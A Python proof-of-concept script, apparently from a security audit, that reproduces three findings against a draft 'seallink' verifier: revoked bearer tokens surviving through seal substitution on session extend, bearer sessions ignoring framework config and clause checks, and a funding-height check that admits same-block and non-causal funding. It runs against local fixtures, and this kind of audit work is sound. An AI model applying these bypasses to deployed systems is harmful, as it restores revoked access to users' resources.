#!/usr/bin/env python3
"""
PoC 09 (HIGH H-10, H-11, & H-12):
  - H-10: `opener_auth_seal` Substitution on `verify_session_open(op="extend")` Resurrects
          Revoked Bearer Tokens (`D19-DEC-8C`, `seallink_verifier.py:1397-1398, 14029-14042, 14180-14231`).
  - H-11: `verify_bearer_session` Completely Ignores `framework_contract.config_sha256` &
          `machine_clause_indices` (`seallink_verifier.py:14415-14423, 14920-14933`).
  - H-12: `_verify_issuance_anchor_live:14349-14355` Checks `seal_tx` (`T`) Funding Inputs
          Against `a_h` Instead of `h_T` (Admitting Same-Block Funding `ph_t == h_T < a_h`
          AND Non-Causal `h_T < ph_t < a_h`) + Depth-2 `row_coin` Gaps (`14342-14345, 14474-14492, 14561-14581`).

Exit 0 iff ALL exploits AND controls reproduce against unmodified draft.19 (fe8cc226).
"""
from __future__ import annotations

import copy
import sys
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT / "tools"))

import build_refusal_matrix as rm
import seallink_ref as sl
import seallink_verifier as sv

GENESIS_MAIN = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"


def _h32(label: str) -> str:
    return sl.sha256(label.encode("utf-8")).hex()


def attack_h10_opener_auth_seal_substitution_on_extend() -> None:
    """
    `D19-DEC-8C` persists `opener_auth_seal` on `open` so spending the opener's `auth_entry`
    seal immediately halts the bearer session.
    BUG: `verify_session_open(op="extend")` re-runs `_verify_named_recipient_auth` with the
    NEW request's `recipient_auth_proof` and UNCONDITIONALLY OVERWRITES `existing["opener_auth_seal"]`
    (`L14227-14231`, `FencedJournal:1397-1398`)!
    Attack:
      1. Compromised device `D_1` (seal `S_1`) opens session `sid` -> bearer token `tok`,
         persisting `opener_auth_seal = S_1`.
      2. Before `D_1`'s revocation spend `S_1` lands (or concurrently on extend), attacker /
         holder rotates or presents second `auth_entry` (`S_2`) on `op="extend"` -> `S_1` is
         overwritten with `S_2` in `FencedJournal`!
      3. Victim spends `S_1` to immediately revoke `D_1`'s bearer session (`D19-DEC-8C`).
      4. Control (NO extend substitution): `verify_bearer_session(tok)` REFUSES `SESSION_INVALID`!
      5. EXPLOIT (after extend with `S_2`): `verify_bearer_session(tok)` **ADMITS** the SAME
         bearer token `tok` even though `D_1`'s `S_1` is confirmed spent!
    """
    fx = rm._build_base_invocation_fixture()
    v = sv.Tier1Verifier(enabled_modules=sv.ALL_OPTIONAL_MODULES, enforce_schemas=True, require_jsonschema=True)
    ch = copy.deepcopy(fx["chain"])
    now = ch["now"]
    ecfg = copy.deepcopy(fx["executor_cfg"])
    k_iss = fx["_keys"]["alice_gr"]
    k_own = fx["_keys"]["alice_own"]

    # Create named recipient id/bob-h10 with TWO auth_entry keys (D_1 with seal S_1, D_2 with seal S_2)
    bob_own = rm._kp("h10-bob-own")
    bob_pol = {"kind": "key", "pk": bob_own["comp"]}
    bob_spk = bytes.fromhex(rm._spk_hex(bob_pol))
    d1_kp = rm._kp("h10-d1")
    d2_kp = rm._kp("h10-d2")
    s1_kp = rm._kp("h10-s1-seal")
    s2_kp = rm._kp("h10-s2-seal")
    s1_pol = {"kind": "key", "pk": s1_kp["comp"]}
    s2_pol = {"kind": "key", "pk": s2_kp["comp"]}
    s1_tx = _h32("h10-s1-tx")
    s2_tx = _h32("h10-s2-tx")
    s1_fund = _h32("h10-s1-fund")
    s2_fund = _h32("h10-s2-fund")

    ae1 = {
        "key": d1_kp["xonly"], "label": "phone-d1",
        "network": "main", "owner": "id/bob-h10",
        "salt": _h32("h10-ae1-salt"), "seal": {"script_policy": s1_pol, "txid": s1_tx, "vout": 0},
        "type": "seallink-auth-entry/1",
    }
    ae2 = {
        "key": d2_kp["xonly"], "label": "laptop-d2",
        "network": "main", "owner": "id/bob-h10",
        "salt": _h32("h10-ae2-salt"), "seal": {"script_policy": s2_pol, "txid": s2_tx, "vout": 0},
        "type": "seallink-auth-entry/1",
    }
    auth_root, auth_pfs = sl.build_salted_set_merkle([ae1, ae2], depth=16, mask_seed=b"\x31" * 32)
    auth_head = {"merkle_root": auth_root, "network": "main", "owner": "id/bob-h10", "seq": 1, "set_kind": "auth", "type": "seallink-set-head/1"}
    auth_h_ca = sl.content_addr(auth_head)
    bob_man = {
        "network": "main", "owner": "id/bob-h10", "seq": 1,
        "sets": {"auth": {"seq": 1, "sha256": auth_h_ca}},
        "type": "seallink-manifest/1",
    }
    bob_man_ca = sl.content_addr(bob_man)
    bob_reg_tx = _h32("h10-bob-reg")
    bob_val = sl.jcs_encode({"m": {"h": bob_man_ca, "s": 1}})
    ch["names"]["id/bob-h10"] = {
        "registration": {"txid": bob_reg_tx, "vout": 0},
        "updates": [{
            "confirmed_height": 749000, "firstupdate_self_funded": True, "op": "NAME_FIRSTUPDATE",
            "output_script_hex": sl.encode_name_output("NAME_FIRSTUPDATE", bob_spk, name=b"id/bob-h10", rand=b"\x55" * 20, value=bob_val).hex(),
            "owner_policy": bob_pol, "txid": bob_reg_tx, "vout": 0,
        }],
    }
    ch["txs"][bob_reg_tx] = {"confirmed_height": 749000, "outputs": {}}
    ch["txs"][s1_fund] = {"confirmed_height": 748900, "outputs": {"0": {"script_pubkey_hex": rm._spk_hex(s1_pol), "value_sat": 2000}}}
    ch["txs"][s2_fund] = {"confirmed_height": 748900, "outputs": {"0": {"script_pubkey_hex": rm._spk_hex(s2_pol), "value_sat": 2000}}}
    ch["txs"][s1_tx] = {"confirmed_height": 749000, "inputs": [rm.make_policy_input(s1_fund, 0, s1_pol)], "outputs": {"0": {"script_pubkey_hex": rm._spk_hex(s1_pol), "value_sat": 1000}}}
    ch["txs"][s2_tx] = {"confirmed_height": 749000, "inputs": [rm.make_policy_input(s2_fund, 0, s2_pol)], "outputs": {"0": {"script_pubkey_hex": rm._spk_hex(s2_pol), "value_sat": 1000}}}

    # Issue a named-recipient revocable grant for id/bob-h10 (mail/read allows bearer session!)
    sess_q = [{"kind": "seallink/count", "max": "10", "resource": "mailbox:id/alice:work", "unit": "calls", "window": "term"}]
    gp = copy.deepcopy(fx["bundle"]["grants"][0]["payload"])
    gp["capabilities"][0]["quotas"] = sess_q
    gp["recipient"] = {
        "mode": "name", "name": "id/bob-h10", "owner_policy": bob_pol,
        "registration": {"txid": bob_reg_tx, "vout": 0},
    }
    g_env = sl.sign_envelope(gp, [k_iss["sk"]])
    gid = sl.object_id(gp)
    itx = fx["invocation"]["payload"]["proof_path"][0]["issuance_txid"]
    iss_dig = sl.signing_digest({"genesis": GENESIS_MAIN, "grant_content_addr": sl.content_addr(g_env), "grant_id": gid, "type": "seallink-issuance/1"}).hex()
    f_01 = sl.encode_opreturn(0x01, iss_dig).hex()
    ch["txs"][itx]["opreturn_hex"] = f_01
    ch["txs"][itx]["outputs"] = {"0": {"script_pubkey_hex": f_01, "value_sat": 0}}
    rm.normalize_chain_fixture(ch)

    manifests = {**fx["bundle"]["manifests"], bob_man_ca: bob_man}
    pf1 = {"entry": ae1, "head": auth_head, "proof": auth_pfs[sl.signing_digest(ae1).hex()]}
    pf2 = {"entry": ae2, "head": auth_head, "proof": auth_pfs[sl.signing_digest(ae2).hex()]}
    sb = _h32("h10-slot-binding")

    open_p = {
        "executor": fx["invocation"]["payload"]["executor"],
        "exp": now + 600, "genesis": GENESIS_MAIN, "iat": now, "network": "main",
        "nonce": _h32("h10-open-nonce"), "op": "open",
        "proof_path": [{"grant_id": gid, "issuance_txid": itx}],
        "quotas": sess_q, "slot_binding": sb, "type": "seallink-session-open/1",
    }
    open_env = sl.sign_envelope(open_p, [d1_kp["sk"]])
    sid = sl.object_id(open_p)
    tok = "a1" * 32

    # Build TWO identical journals: j_ctrl (no extend) and j_exp (with extend using D_2/S_2)
    j_ctrl = sv.FencedJournal(_h32("h10-j-ctrl"), chain_scope=("main", GENESIS_MAIN))
    j_exp = sv.FencedJournal(_h32("h10-j-exp"), chain_scope=("main", GENESIS_MAIN))
    b_d1 = {"grants": [g_env], "manifests": manifests, "recipient_auth_proof": pf1}
    r_open_c = v.verify_session_open(open_env, b_d1, sv.ChainView(ch), j_ctrl, ecfg, bearer_token=tok)
    r_open_e = v.verify_session_open(open_env, b_d1, sv.ChainView(ch), j_exp, ecfg, bearer_token=tok)
    assert r_open_c.verdict == "ADMIT" and r_open_e.verdict == "ADMIT", f"Open failed: {r_open_c} {r_open_e}"
    assert j_ctrl.sessions_by_id[sid]["opener_auth_seal"]["txid"] == s1_tx

    # EXPLOIT STEP: Extend the SAME session `sid` authenticating with D_2 (`S_2`), overwriting opener_auth_seal!
    ext_p = {
        "executor": fx["invocation"]["payload"]["executor"],
        "exp": now + 900, "genesis": GENESIS_MAIN, "iat": now, "network": "main",
        "nonce": _h32("h10-ext-nonce"), "op": "extend",
        "proof_path": [{"grant_id": gid, "issuance_txid": itx}],
        "quotas": sess_q, "session_id": sid, "slot_binding": sb, "type": "seallink-session-open/1",
    }
    ext_env = sl.sign_envelope(ext_p, [d2_kp["sk"]])
    b_d2 = {"grants": [g_env], "manifests": manifests, "recipient_auth_proof": pf2}
    r_ext = v.verify_session_open(ext_env, b_d2, sv.ChainView(ch), j_exp, ecfg)
    assert r_ext.verdict == "ADMIT", f"Extend failed: {r_ext}"
    assert j_exp.sessions_by_id[sid]["opener_auth_seal"]["txid"] == s2_tx

    # NOW victim revokes compromised device D_1 by spending S_1 on-chain!
    ch_rev = copy.deepcopy(ch)
    s1_spend_tx = _h32("h10-s1-revoked")
    ch_rev["txs"][s1_tx]["outputs"]["0"]["spent_by_txid"] = s1_spend_tx
    ch_rev["txs"][s1_spend_tx] = {"confirmed_height": 750000, "inputs": [rm.make_policy_input(s1_tx, 0, s1_pol)], "outputs": {"0": {"script_pubkey_hex": rm._spk_hex(s1_pol), "value_sat": 500}}}
    rm.normalize_chain_fixture(ch_rev)
    chv_rev = sv.ChainView(ch_rev)

    # Control: WITHOUT extend substitution, spending S_1 immediately kills D_1's bearer token!
    r_bs_ctrl = v.verify_bearer_session(
        tok, sb, chv_rev, j_ctrl,
        grant_env=g_env, presented_manifests=manifests,
        action="mail/read", target="mailbox:id/alice:work",
        arguments={"folder": "Invoices", "message_id": "m1"},
        actual_message_meta={"folder": "Invoices"}, executor_cfg=ecfg,
    )
    # EXPLOIT: AFTER extend with S_2, D_1's EXACT SAME bearer token `tok` SURVIVES S_1 revocation -> ADMIT!
    r_bs_exp = v.verify_bearer_session(
        tok, sb, chv_rev, j_exp,
        grant_env=g_env, presented_manifests=manifests,
        action="mail/read", target="mailbox:id/alice:work",
        arguments={"folder": "Invoices", "message_id": "m1"},
        actual_message_meta={"folder": "Invoices"}, executor_cfg=ecfg,
    )

    print("[H-10 - `opener_auth_seal` Substitution on `extend` Resurrects Revoked Bearer Token]")
    print(f"  After open(D_1/S_1):               opener_auth_seal={s1_tx[:12]}..")
    print(f"  After extend(D_2/S_2):             opener_auth_seal={j_exp.sessions_by_id[sid]['opener_auth_seal']['txid'][:12]}.. (S_1 OVERWRITTEN!)")
    print(f"  Control (S_1 spent, no extend):    verify_bearer_session={r_bs_ctrl.verdict}/{r_bs_ctrl.refusal_code}")
    print(f"  EXPLOIT (S_1 spent, post-extend):  verify_bearer_session={r_bs_exp.verdict} (REVOKED D_1 TOKEN STILL LIVE!)")

    assert r_bs_ctrl.verdict == "REFUSE" and r_bs_ctrl.refusal_code == "SESSION_INVALID"
    assert r_bs_exp.verdict == "ADMIT"


def attack_h11_bearer_session_ignores_framework_config_and_clauses() -> None:
    """
    `admit_and_reserve` (`L13776-13805`) verifies `framework_contract.config_sha256` AND
    `framework_contract.machine_clause_indices`.
    `verify_bearer_session` (`L14415-14423, 14920-14933`) validates `framework_contract_env`
    for seal liveness ONLY and NEVER returns it or passes it to `_verify_contract_disclosed_clauses`!
    Result: Under a mismatched `executor_cfg["runtime_config_sha256"]` AND omitted framework
    machine clause, `admit_and_reserve` REFUSES `CONTRACT_CONFIG_MISMATCH` while
    `verify_bearer_session` **ADMITS**!
    """
    fx = rm._build_base_invocation_fixture()
    v = sv.Tier1Verifier(enabled_modules=sv.ALL_OPTIONAL_MODULES, enforce_schemas=True, require_jsonschema=True)
    ch = copy.deepcopy(fx["chain"])
    now = ch["now"]
    ecfg = copy.deepcopy(fx["executor_cfg"])
    ecfg["actions"] = ["mail/read", "agent/session"]
    k_alice = fx["_keys"]["alice_gr"]
    k_bob = fx["_keys"]["agent_req"]
    alice_pin = fx["bundle"]["grants"][0]["payload"]["issuer"]
    bob_own = rm._kp("h11-bob-own")
    bob_pol = {"kind": "key", "pk": bob_own["comp"]}
    bob_spk = bytes.fromhex(rm._spk_hex(bob_pol))
    bob_reg_tx = _h32("h11-bob-reg")
    bob_pin = {"name": "id/bob-h11", "owner_policy": bob_pol, "registration": {"txid": bob_reg_tx, "vout": 0}}
    ch["names"]["id/bob-h11"] = {
        "registration": {"txid": bob_reg_tx, "vout": 0},
        "updates": [{
            "confirmed_height": 749000, "firstupdate_self_funded": True, "op": "NAME_FIRSTUPDATE",
            "output_script_hex": sl.encode_name_output("NAME_FIRSTUPDATE", bob_spk, name=b"id/bob-h11", rand=b"\x66" * 20, value=sl.jcs_encode({"link": {"grant": k_bob["xonly"]}})).hex(),
            "owner_policy": bob_pol, "txid": bob_reg_tx, "vout": 0,
        }],
    }
    ch["txs"][bob_reg_tx] = {"confirmed_height": 749000, "outputs": {}}

    # Create framework contract with config_sha256 = CFG_FW and 1 mandatory machine clause (idx 0)!
    sess_q11 = [{"kind": "seallink/count", "max": "10", "resource": "mailbox:id/alice:work", "unit": "calls", "window": "term"}]
    base_cap11 = copy.deepcopy(fx["bundle"]["grants"][0]["payload"]["capabilities"][0])
    base_cap11["quotas"] = sess_q11
    cfg_fw = _h32("h11-required-framework-config")
    cfg_wrong = _h32("h11-WRONG-runtime-config")
    fw_cl_salt = _h32("h11-fw-cl-salt")
    fw_clause = {"machine_terms": {"capabilities": [base_cap11], "config_sha256": cfg_fw}, "title": "fw-rules"}
    fw_cl_comm = sl.clause_commit(fw_cl_salt, fw_clause)
    fw_seal_kp = rm._kp("h11-fw-seal")
    fw_seal_pol = {"kind": "key", "pk": fw_seal_kp["comp"]}
    fw_fund = _h32("h11-fw-fund")
    fw_stx = _h32("h11-fw-stx")
    fw_anc = _h32("h11-fw-anc")
    ch["txs"][fw_fund] = {"confirmed_height": 748900, "outputs": {"0": {"script_pubkey_hex": rm._spk_hex(fw_seal_pol), "value_sat": 2000}}}
    ch["txs"][fw_stx] = {"confirmed_height": 749000, "inputs": [rm.make_policy_input(fw_fund, 0, fw_seal_pol)], "outputs": {"0": {"script_pubkey_hex": rm._spk_hex(fw_seal_pol), "value_sat": 1000}}}

    alice_np = {k: alice_pin[k] for k in ("name", "owner_policy", "registration")}
    parties = [
        {"name_pin": alice_np, "party_id": "p-iss", "role": "issuer", "signing_policy": {"m": 1, "pks": [k_alice["xonly"]]}},
        {"name_pin": bob_pin, "party_id": "p-rcpt", "role": "recipient", "signing_policy": {"m": 1, "pks": [k_bob["xonly"]]}},
    ]
    g_na = max(760000, int(fx["bundle"]["grants"][0]["payload"]["not_after_height"]))
    fw_c = {
        "clause_commitments": [fw_cl_comm], "config_sha256": cfg_fw,
        "contract_salt": _h32("h11-fw-salt"), "genesis": GENESIS_MAIN,
        "machine_clause_indices": [0], "network": "main", "parties": parties,
        "profile": "seallink/framework-v1",
        "seal": {"script_policy": fw_seal_pol, "txid": fw_stx, "vout": 0},
        "type": "seallink-contract/1",
        "window": {"not_after_height": g_na, "not_before_height": 749000},
    }
    fw_id = sl.object_id(fw_c)
    f_fw07 = sl.encode_opreturn(0x07, fw_id).hex()
    ch["txs"][fw_anc] = {"block_time": now - 30, "confirmed_height": 749050, "inputs": [rm.make_policy_input(fw_fund, 0, fw_seal_pol)], "opreturn_hex": f_fw07, "outputs": {"0": {"script_pubkey_hex": f_fw07, "value_sat": 0}}}

    # Child contract bound to framework_id = fw_id (no config_sha256 or machine clauses of its own)
    c_seal_kp = rm._kp("h11-c-seal")
    c_seal_pol = {"kind": "key", "pk": c_seal_kp["comp"]}
    c_fund = _h32("h11-c-fund")
    c_stx = _h32("h11-c-stx")
    c_anc = _h32("h11-c-anc")
    ch["txs"][c_fund] = {"confirmed_height": 748900, "outputs": {"0": {"script_pubkey_hex": rm._spk_hex(c_seal_pol), "value_sat": 2000}}}
    ch["txs"][c_stx] = {"confirmed_height": 749000, "inputs": [rm.make_policy_input(c_fund, 0, c_seal_pol)], "outputs": {"0": {"script_pubkey_hex": rm._spk_hex(c_seal_pol), "value_sat": 1000}}}
    child_c = {
        "clause_commitments": [_h32("h11-child-cl0")], "contract_salt": _h32("h11-c-salt"),
        "framework_id": fw_id, "genesis": GENESIS_MAIN,
        "machine_clause_indices": [], "network": "main", "parties": parties,
        "profile": "seallink/child-v1",
        "seal": {"script_policy": c_seal_pol, "txid": c_stx, "vout": 0},
        "type": "seallink-contract/1",
        "window": {"not_after_height": g_na, "not_before_height": 749000},
    }
    child_cid = sl.object_id(child_c)
    f_c07 = sl.encode_opreturn(0x07, child_cid).hex()
    ch["txs"][c_anc] = {"block_time": now - 30, "confirmed_height": 749060, "inputs": [rm.make_policy_input(c_fund, 0, c_seal_pol)], "opreturn_hex": f_c07, "outputs": {"0": {"script_pubkey_hex": f_c07, "value_sat": 0}}}

    # Assents for both contracts
    def _assents(tid: str, tag: str):
        a1 = sl.sign_envelope({"expires_at": now + 3600, "genesis": GENESIS_MAIN, "issued_at": now - 60, "network": "main", "nonce": _h32(f"{tag}-1"), "party_id": "p-iss", "party_name": alice_pin["name"], "party_role": "issuer", "target_id": tid, "target_type": "seallink-contract/1", "type": "seallink-assent/1"}, [k_alice["sk"]])
        a2 = sl.sign_envelope({"expires_at": now + 3600, "genesis": GENESIS_MAIN, "issued_at": now - 60, "network": "main", "nonce": _h32(f"{tag}-2"), "party_id": "p-rcpt", "party_name": bob_pin["name"], "party_role": "recipient", "target_id": tid, "target_type": "seallink-contract/1", "type": "seallink-assent/1"}, [k_bob["sk"]])
        return [a1, a2]

    fw_assents = _assents(fw_id, "h11-fwa")
    c_assents = _assents(child_cid, "h11-ca")

    # Bind grant to child_cid (keep key recipient = k_bob so open/inv signs cleanly with k_bob!)
    gp = copy.deepcopy(fx["bundle"]["grants"][0]["payload"])
    gp["capabilities"][0]["quotas"] = sess_q11
    gp["recipient"] = {"key": k_bob["xonly"], "mode": "key"}
    gp["contract_id"] = child_cid
    g_env = sl.sign_envelope(gp, [k_alice["sk"]])
    gid = sl.object_id(gp)
    itx = fx["invocation"]["payload"]["proof_path"][0]["issuance_txid"]
    iss_dig = sl.signing_digest({"contract_id": child_cid, "genesis": GENESIS_MAIN, "grant_content_addr": sl.content_addr(g_env), "grant_id": gid, "type": "seallink-issuance/1"}).hex()
    f_01 = sl.encode_opreturn(0x01, iss_dig).hex()
    ch["txs"][itx]["opreturn_hex"] = f_01
    ch["txs"][itx]["outputs"] = {"0": {"script_pubkey_hex": f_01, "value_sat": 0}}
    rm.normalize_chain_fixture(ch)
    chv = sv.ChainView(ch)

    # Open session while runtime_config_sha256 == cfg_fw (honest open!)
    ecfg_ok = {**ecfg, "runtime_config_sha256": cfg_fw}
    open_p = {
        "executor": fx["invocation"]["payload"]["executor"],
        "exp": now + 600, "genesis": GENESIS_MAIN, "iat": now, "network": "main",
        "nonce": _h32("h11-open-n"), "op": "open",
        "proof_path": [{"grant_id": gid, "issuance_txid": itx}],
        "quotas": sess_q11,
        "slot_binding": _h32("h11-sb"), "type": "seallink-session-open/1",
    }
    open_env = sl.sign_envelope(open_p, [k_bob["sk"]])
    tok = "b2" * 32
    j = sv.FencedJournal(_h32("h11-journal"), chain_scope=("main", GENESIS_MAIN))
    bundle_open = {
        "contract_assents": c_assents, "contract": child_c, "contract_anchor_txid": c_anc,
        "framework_assents": fw_assents, "framework_contract": fw_c, "framework_anchor_txid": fw_anc,
        "framework_disclosed_clauses": {"0": {"clause": fw_clause, "salt_hex": fw_cl_salt}},
        "grants": [g_env], "manifests": fx["bundle"]["manifests"],
    }
    r_open = v.verify_session_open(open_env, bundle_open, chv, j, ecfg_ok, bearer_token=tok)
    assert r_open.verdict == "ADMIT", f"Open failed: {r_open}"

    # NOW runtime config drifts to WRONG config_sha256 (`cfg_wrong != cfg_fw`) AND framework machine_clause is omitted!
    ecfg_bad = {**ecfg, "runtime_config_sha256": cfg_wrong}

    # Control: direct admit_and_reserve catches framework config_sha256 mismatch -> REFUSE CONTRACT_CONFIG_MISMATCH!
    inv_p = {
        "action": "mail/read", "arguments": {"folder": "Invoices", "message_id": "m1"},
        "executor": fx["invocation"]["payload"]["executor"],
        "exp": now + 300, "genesis": GENESIS_MAIN, "iat": now, "network": "main",
        "nonce": _h32("h11-inv-n"), "proof_path": [{"grant_id": gid, "issuance_txid": itx}],
        "target": "mailbox:id/alice:work", "type": "seallink-invocation/1",
    }
    inv_env = sl.sign_envelope(inv_p, [k_bob["sk"]])
    r_inv_ctrl = v.admit_and_reserve(inv_env, bundle_open, chv, sv.FencedJournal(_h32("h11-j2"), chain_scope=("main", GENESIS_MAIN)), ecfg_bad, actual_message_meta={"folder": "Invoices"})

    # EXPLOIT: verify_bearer_session COMPLETELY IGNORES framework_contract.config_sha256 & machine_clause_indices -> ADMIT!
    r_bs_exp = v.verify_bearer_session(
        tok, _h32("h11-sb"), chv, j,
        grant_env=g_env, contract_env=child_c, framework_contract_env=fw_c,
        presented_manifests=fx["bundle"]["manifests"],
        action="mail/read", target="mailbox:id/alice:work",
        arguments={"folder": "Invoices", "message_id": "m1"},
        actual_message_meta={"folder": "Invoices"}, executor_cfg=ecfg_bad,
    )

    print("[H-11 - `verify_bearer_session` Ignores `framework_contract.config_sha256` & `machine_clause_indices`]")
    print(f"  Control (admit_and_reserve w/ drifted config):      {r_inv_ctrl.verdict}/{r_inv_ctrl.refusal_code}")
    print(f"  EXPLOIT (verify_bearer_session w/ drifted config):  {r_bs_exp.verdict} (FRAMEWORK CONFIG & CLAUSES BYPASSED!)")

    assert r_inv_ctrl.verdict == "REFUSE" and r_inv_ctrl.refusal_code == "CONTRACT_CONFIG_MISMATCH"
    assert r_bs_exp.verdict == "ADMIT"


def attack_h12_seal_tx_funding_against_ah_instead_of_ht() -> None:
    """
    `SPEC-06 §4` & `D19-FIX-05` require every funding input of `T` (`seal_tx`, confirmed at `h_T`)
    to be confirmed STRICTLY BEFORE `T` (`ph_t < h_T`).
    BUG (`seallink_verifier.py:14351-14355`): `_verify_issuance_anchor_live` checks `ph_t >= a_h`
    instead of `ph_t >= h_T`!
    Whenever `h_T < a_h`:
      12A: Same-block funding of `seal_tx` (`ph_t == h_T < a_h`) is ADMITTED!
      12B: Physically impossible non-causal `h_T < ph_t < a_h` (`seal_tx` funded by a tx in a FUTURE block!) is ADMITTED!
    """
    fx = rm._build_base_invocation_fixture()
    v = sv.Tier1Verifier(enabled_modules=sv.ALL_OPTIONAL_MODULES, enforce_schemas=True, require_jsonschema=True)
    ch = copy.deepcopy(fx["chain"])
    g0 = fx["bundle"]["grants"][0]
    gp = g0["payload"]
    pe0 = fx["invocation"]["payload"]["proof_path"][0]
    itx = pe0["issuance_txid"]
    r_h = ch["blocks"][gp["recent_block"]]
    stx = gp["revocation"]["seal"]["txid"]
    h_a = ch["txs"][itx]["confirmed_height"]
    h_t = h_a - 5
    ch["txs"][stx]["confirmed_height"] = h_t
    seal_pol = gp["revocation"]["seal"]["script_policy"]
    fund_tx = _h32("h12-seal-funder")
    ch["txs"][stx]["inputs"] = [rm.make_policy_input(fund_tx, 0, seal_pol)]

    # Control: when h_T == a_h and ph_t == h_T (same block), _verify_issuance_anchor_live REFUSES CHAIN_TX_CONSTRUCTION!
    ch_ctrl = copy.deepcopy(ch)
    ch_ctrl["txs"][stx]["confirmed_height"] = h_a
    ch_ctrl["txs"][fund_tx] = {"confirmed_height": h_a, "outputs": {"0": {"script_pubkey_hex": rm._spk_hex(seal_pol), "value_sat": 2000}}}
    rm.normalize_chain_fixture(ch_ctrl)
    err_ctrl = v._verify_issuance_anchor_live(g0, pe0, sv.ChainView(ch_ctrl), recent_height=r_h)

    # EXPLOIT 12A: h_T = a_h - 5 AND ph_t == h_T (SAME BLOCK funding of seal_tx!) -> ADMIT (None)!
    ch_12a = copy.deepcopy(ch)
    ch_12a["txs"][fund_tx] = {"confirmed_height": h_t, "outputs": {"0": {"script_pubkey_hex": rm._spk_hex(seal_pol), "value_sat": 2000}}}
    rm.normalize_chain_fixture(ch_12a)
    err_12a = v._verify_issuance_anchor_live(g0, pe0, sv.ChainView(ch_12a), recent_height=r_h)

    # EXPLOIT 12B: Physically impossible non-causal h_T < ph_t < a_h (seal_tx spends a FUTURE block!) -> ADMIT (None)!
    ch_12b = copy.deepcopy(ch)
    ch_12b["txs"][fund_tx] = {"confirmed_height": h_t + 3, "outputs": {"0": {"script_pubkey_hex": rm._spk_hex(seal_pol), "value_sat": 2000}}}
    rm.normalize_chain_fixture(ch_12b)
    err_12b = v._verify_issuance_anchor_live(g0, pe0, sv.ChainView(ch_12b), recent_height=r_h)

    print("[H-12 - `_verify_issuance_anchor_live` Checks `seal_tx` Funding Against `a_h` Instead of `h_T`]")
    print(f"  Control (h_T==a_h, same-block ph_t==h_T):           err={err_ctrl}")
    print(f"  12A EXPLOIT (h_T=a_h-5, same-block ph_t==h_T):      err={err_12a} (SAME-BLOCK FUNDING ADMITTED!)")
    print(f"  12B EXPLOIT (non-causal h_T < ph_t=h_T+3 < a_h):    err={err_12b} (FUTURE-BLOCK FUNDING ADMITTED!)")

    assert err_ctrl == "CHAIN_TX_CONSTRUCTION"
    assert err_12a is None and err_12b is None


if __name__ == "__main__":
    attack_h10_opener_auth_seal_substitution_on_extend()
    attack_h11_bearer_session_ignores_framework_config_and_clauses()
    attack_h12_seal_tx_funding_against_ah_instead_of_ht()
    print("POC_09_REPRODUCED_OK")
